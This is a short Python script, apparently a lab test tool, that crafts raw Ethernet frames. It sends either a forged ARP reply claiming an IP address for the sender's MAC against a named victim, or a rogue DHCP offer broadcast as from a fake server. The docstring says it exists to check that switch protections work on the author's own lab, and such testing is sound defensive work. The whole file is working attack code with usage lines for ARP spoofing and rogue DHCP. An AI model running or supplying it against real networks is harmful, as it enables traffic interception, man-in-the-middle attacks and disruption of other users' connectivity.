"""Send one fake frame, to prove that a switch protection works. Only on our own lab.

  sudo python3 l2-attack.py dhcp CARD                          a DHCP offer, as a fake server would send
  sudo python3 l2-attack.py arp  CARD FAKE_IP VICTIM_IP VICTIM_MAC   "FAKE_IP is me"
"""
import socket
import struct
import sys

kind, card = sys.argv[1:3]
s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
s.bind((card, 0))
me = s.getsockname()[4]


def checksum(data):
    total = sum(struct.unpack(f"!{len(data) // 2}H", data))
    while total >> 16:
        total = (total & 0xFFFF) + (total >> 16)
    return ~total & 0xFFFF


if kind == "arp":
    fake, victim, victim_mac = sys.argv[3:6]
    victim_mac = bytes.fromhex(victim_mac.replace(":", "").replace(".", ""))
    frame = victim_mac + me + b"\x08\x06" + struct.pack("!HHBBH", 1, 0x0800, 6, 4, 2) \
        + me + socket.inet_aton(fake) + victim_mac + socket.inet_aton(victim)
else:
    offer = struct.pack("!4BIHH4s4s4s4s16s192x", 2, 1, 6, 0, 0x1234, 0, 0x8000, b"", socket.inet_aton("10.9.9.9"),
                        b"", b"", me) + b"\x63\x82\x53\x63" + b"\x35\x01\x02" + b"\xff"
    offer += bytes(300 - len(offer))
    udp = struct.pack("!4H", 67, 68, 8 + len(offer), 0) + offer     # UDP checksum 0: not used
    ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 20 + len(udp), 0, 0, 64, 17, 0, socket.inet_aton("10.9.9.1"), b"\xff" * 4)
    ip = ip[:10] + struct.pack("!H", checksum(ip)) + ip[12:]
    frame = b"\xff" * 6 + me + b"\x08\x00" + ip + udp
s.send(frame)
print("sent")
